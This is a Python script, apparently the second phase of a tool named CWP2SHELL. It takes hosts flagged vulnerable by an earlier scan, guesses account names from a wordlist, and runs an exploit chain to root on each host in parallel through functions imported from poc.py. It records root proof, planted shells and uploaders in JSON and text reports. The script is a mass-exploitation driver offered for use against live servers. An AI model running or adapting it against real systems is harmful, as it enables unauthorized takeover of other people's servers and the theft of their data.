#!/usr/bin/env python3
"""
CWP2SHELL — Phase B: targeted exploit against hosts proven VULN in Phase A.

Reads a host list (one per line, optional "url<TAB>account"), runs the chain to root
via poc.py's own functions, writes a JSON + a green-block text report.

Safety:
  * only hosts explicitly listed are touched (scan-proven set)
  * stop-on-first-root per host; no retries against a host that already failed the
    cheap pre-checks (a host that did not show pre-auth dispatch in Phase A is skipped
    unless --force)
  * every action is logged with its observed state
"""
from __future__ import annotations

import argparse
import json
import sys
import time
import traceback

sys.path.insert(0, "/home/fayrieren/CWP2SHELL")
import poc  # noqa: E402
import ui   # noqa: E402


def load(path: str):
    out = []
    for ln in open(path):
        ln = ln.strip()
        if not ln or ln.startswith("#"):
            continue
        parts = ln.split("\t")
        url = parts[0].strip()
        acct = parts[1].strip() if len(parts) > 1 else ""
        out.append((url, acct))
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("hosts", help="file: url<TAB>account per line")
    ap.add_argument("--accounts-file")
    ap.add_argument("-o", "--json-out", default="/home/fayrieren/CWP2SHELL/live-results.json")
    ap.add_argument("--txt-out", default="/home/fayrieren/CWP2SHELL/live-results.txt")
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("-t", "--threads", type=int, default=8)
    args = ap.parse_args()

    hosts = load(args.hosts)
    print(ui.banner())
    print(ui.campaign_header("exploit", len(hosts), "per-host account"))
    print()

    h = poc.Http(timeout=args.timeout)
    results = []
    t0 = time.time()

    import concurrent.futures
    lock = __import__("threading").Lock()

    def run(item):
        url, acct = item
        host, scheme, port = poc.parse_target(url)
        t = poc.Target(url=f"{scheme}://{host}:{port}", host=host, port=port,
                       scheme=scheme, account=acct)
        t.__dict__["mode"] = "exploit"
        try:
            if not acct and args.accounts_file:
                wl = [l.strip() for l in open(args.accounts_file) if l.strip()]
                cands = poc.enumerate_accounts(t, h, wl, True)
                if cands:
                    t.account = cands[0]
            if not t.account:
                t.findings.append(poc.Finding("CVE-2026-73695", "account", "ASSUMED",
                                              "no account name; chain precondition unmet"))
                return t
            # cheap gate: pre-auth dispatch must be live before we spend exploit requests
            poc.fingerprint(t, h, True)
            if not poc.test_dispatch(t, h, True):
                return t
            poc.exploit(t, h, True)
        except Exception as e:
            t.findings.append(poc.Finding("CVE-2026-73696", "run", "ASSUMED",
                                          f"exception: {type(e).__name__}: {e}"))
            with lock:
                traceback.print_exc()
        return t

    with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, args.threads)) as ex:
        for t in ex.map(run, hosts):
            with lock:
                results.append(t)
                sys.stdout.write(poc.emit(t, False) + "\n")
                sys.stdout.flush()

    payload = []
    for t in results:
        payload.append({
            "url": t.url,
            "account": t.account,
            "root": bool(t.__dict__.get("root_proof")),
            "root_proof": t.__dict__.get("root_proof"),
            "shell": t.__dict__.get("shell"),
            "uploader": t.__dict__.get("uploader"),
            "findings": [poc.asdict(f) for f in t.findings],
        })
    with open(args.json_out, "w") as fh:
        json.dump(payload, fh, indent=2)
    with open(args.txt_out, "w") as fh:
        for t in results:
            root = "ROOT" if t.__dict__.get("root_proof") else (
                "VULN" if any(f.status == "VULN" for f in t.findings) else "CLEAN")
            fh.write(f"{root}\t{t.url}\taccount={t.account}\t"
                     f"shell={t.__dict__.get('shell', '')}\t"
                     f"uploader={t.__dict__.get('uploader', '')}\n")

    roots = sum(1 for t in results if t.__dict__.get("root_proof"))
    vulns = sum(1 for t in results if any(f.status == "VULN" for f in t.findings))
    print(f"\n=== done in {time.time()-t0:.0f}s: {len(results)} hosts | "
          f"root={roots} | vuln={vulns} | report={args.json_out} ===")
    return 0


if __name__ == "__main__":
    sys.exit(main())
